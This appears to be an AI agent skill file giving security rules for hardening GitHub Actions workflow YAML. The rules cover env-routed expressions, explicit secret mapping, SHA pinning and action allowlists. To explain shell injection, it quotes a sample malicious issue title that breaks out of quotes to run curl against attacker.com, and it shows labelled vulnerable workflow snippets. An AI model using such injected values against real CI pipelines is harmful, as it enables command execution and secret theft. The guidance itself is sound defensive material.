---
name: secure-github-actions
description: "Harden GitHub Actions workflows against supply-chain and injection attacks when creating, modifying, or reviewing a `.github/workflows/*.yml` file. Skip for unrelated CI work (other CI providers, test harnesses, dependency pinning)."
license: MIT
source_tier: third_party
category: security
capabilities: []
allowed-tools: []
metadata:
  upstream_repo: "intercom/skills"
  upstream_commit: 65f4ac92dc3fb87e2fc37461aa4c5107d223648e
  upstream_path: plugins/security-tools/skills/secure-github-actions/SKILL.md
  extraction: 'SKILL.md + references/*.md only; scripts/agents/assets/host references stripped; see skills/NOTICE.md'
---

> **Jarvis gate:** Review/draft first; workflow changes land via normal review/CI, never weaken checks to go green; secrets never printed.

# Secure GitHub Actions

Enforces supply chain hardening rules for GitHub Actions workflows. Every rule below
addresses a real vulnerability class found in security audits of production workflows.

## When to Use

- Writing a new `.github/workflows/*.yml` file
- Modifying an existing workflow
- Reviewing a PR that touches workflow files
- Adding a secret, action reference, or reusable workflow call
- Configuring `claude-code-action` or `claude-code-base-action`

## When NOT to Use This Skill

This skill is specifically for **GitHub Actions workflow YAML files**. If you reach it
but the actual task is one of the below, **step aside**: say in a single line that the
rules here only apply to `.github/workflows/*.yml` edits and continue with the real task.
Do not run the audit grep commands or the pre-PR checklist on unrelated code.

- **Other CI providers** — any non-GitHub-Actions CI config (a Buildkite pipeline, a
  CircleCI/GitLab/Jenkins config, etc.) — use that provider's own tooling
- **Test / e2e harness setup** (Playwright, Cypress, or any framework) that does not edit a workflow YAML
- **Dependency or lockfile pinning** in a package manifest of any language
  (`package.json`, `Gemfile`, `pom.xml`, `go.mod`, `requirements.txt`, `Cargo.toml`, …) —
  even though supply-chain–adjacent, the rules below are about workflow YAML idioms
- **Generic CI investigation** with no workflow file change in scope
- **Package supply-chain questions** for any ecosystem (npm, RubyGems, Maven, Go modules,
  PyPI, crates, …) — use a package supply-chain scanner

If a workflow file is *also* in scope alongside one of the above, apply the rules
to the workflow file and step aside for the rest.

## The Rules

### Rules 1-11: All Repositories

### Rule 1: No `${{ }}` in `run:` blocks

**Never** interpolate any `${{ }}` expression directly in a `run:` block — route
everything through `env:` variables. This applies to all expressions, not just
attacker-controlled ones:

- **Attacker-controlled values** (`github.event.*`, `inputs.*`) — shell injection risk
- **Secrets** (`secrets.*`) — leak via `set -x`, shell errors, and process listings
- **Context values** (`github.repository`, `github.run_id`, `steps.*.outputs.*`) — trains
  bad habits, zizmor flags them, and any future refactor that introduces attacker input
  into the same block inherits the anti-pattern

```yaml
# VULNERABLE — attacker-controlled title executes as shell
run: |
  TITLE="${{ github.event.issue.title }}"

# ALSO WRONG — "not attacker-controlled" is not an excuse
run: |
  gh issue edit "${{ github.event.issue.number }}" --repo "${{ github.repository }}"
  curl -H "Authorization: Bearer ${{ secrets.GITHUB_TOKEN }}" "$URL"

# SAFE — env vars are set before shell parses the script
env:
  ISSUE_TITLE: ${{ github.event.issue.title }}
  ISSUE_NUMBER: ${{ github.event.issue.number }}
  REPO: ${{ github.repository }}
  GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
run: |
  echo "$ISSUE_TITLE"
  gh issue edit "$ISSUE_NUMBER" --repo "$REPO"
```

**Why:** GitHub expands `${{ }}` expressions via string interpolation *before* the shell
sees the script. A malicious issue title like `"; curl attacker.com; "` breaks out of
quotes and executes arbitrary commands. Env vars are injected as process environment,
not text substitution, so shell metacharacters are inert.

Even "safe" values like `github.repository` or `secrets.GITHUB_TOKEN` should go through
`env:` — secrets can leak via `set -x` or shell error messages, and allowing some `${{ }}`
in `run:` blocks trains the pattern as acceptable, leading to copy-paste injection bugs
when the same block is extended with attacker-controlled values later.

**Simple rule: if you see `${{ }}` inside a `run:` block, it's wrong. Move it to `env:`.**

**Highest-risk expressions** (attacker-controlled — shell injection):
- `github.event.issue.title`, `.body`
- `github.event.comment.body`
- `github.event.pull_request.title`, `.body`, `.head.ref`
- `github.event.label.name`
- `github.event.review.body`
- `inputs.*` (workflow_dispatch, workflow_call)

**Still wrong in `run:` blocks** (not attacker-controlled, but banned):
- `secrets.*` — leak risk via shell diagnostics
- `github.repository`, `github.run_id`, `github.server_url`
- `steps.*.outputs.*`, `needs.*.outputs.*`, `job.status`
- `github.event.issue.number`, `github.event.pull_request.number`

**Safe in `with:` blocks** (YAML context, no shell): `${{ }}` in action `with:` inputs
is safe from *shell* injection, but still a prompt injection vector if passed to AI tools.

### Rule 2: No `secrets: inherit`

Always use explicit `secrets:` mapping when calling reusable workflows. List exactly
which secrets the called workflow needs.

```yaml
# VULNERABLE — exposes ALL repo secrets to the called workflow
jobs:
  notify:
    uses: your-org/shared-workflows/.github/workflows/notify.yml@9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c # v2.3.1
    secrets: inherit

# SAFE — only passes what's needed
jobs:
  notify:
    uses: your-org/shared-workflows/.github/workflows/notify.yml@9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c # v2.3.1
    secrets:
      SLACK_BOT_TOKEN: ${{ secrets.SLACK_BOT_TOKEN }}
```

**Why:** `secrets: inherit` passes every secret the caller has access to. If the
called workflow is compromised, every secret is exfiltrated.

### Rule 3: SHA-pin all action references

Pin every `uses:` reference to a full commit SHA with a version comment.

```yaml
# VULNERABLE — mutable tag, can change without notice
uses: actions/checkout@v4
uses: anthropics/claude-code-action@v1
uses: anthropics/claude-code-base-action@beta

# SAFE — immutable SHA with human-readable comment
uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
uses: anthropics/claude-code-action@ad30de060ff4bb30eaa7e07042e4aebacfae7dac # v1.0.29
```

**How to resolve a SHA:**
```bash
# For tags:
gh api repos/{owner}/{repo}/git/ref/tags/{tag} --jq '.object.sha'
# For branches:
gh api repos/{owner}/{repo}/git/ref/heads/{branch} --jq '.object.sha'
```

**Why:** Tags and branches are mutable. A compromised upstream repo can point `@v1` to
malicious code. SHAs are immutable — the only tamper-proof reference.
<!-- Jarvis claim gate: UNVERIFIED — the line above describes a third-party/topic source, not a Jarvis audit-integrity claim. -->

### Rule 4: Trusted actions only

Restrict which actions can run in your org (Settings → Actions → *Allow select actions*).
A tight allowlist is a strong supply-chain control. A good baseline:

- `actions/*`, `github/*` — GitHub first-party (org-level toggle)
- Your own org's actions (`your-org/*`)
- `anthropics/*` — Claude code actions, if used
- A short, explicitly-vetted list of third-party actions you actually depend on
  (e.g. `ruby/setup-ruby`, `pnpm/action-setup`) — each pinned by SHA
- `aws-actions/configure-aws-credentials` (or your cloud's equivalent) if you
  follow Rule 14 — OIDC credential exchange needs it, so a tight allowlist
  without it blocks the safe pattern

Anything not on the allowlist is blocked. Before adding a new third-party action, prefer
`gh` CLI or `actions/github-script` over taking on a new dependency.

```yaml
# Instead of a third-party action:

> Continued in `references/overflow.md` (extracted overflow beyond the 8000-char budget).
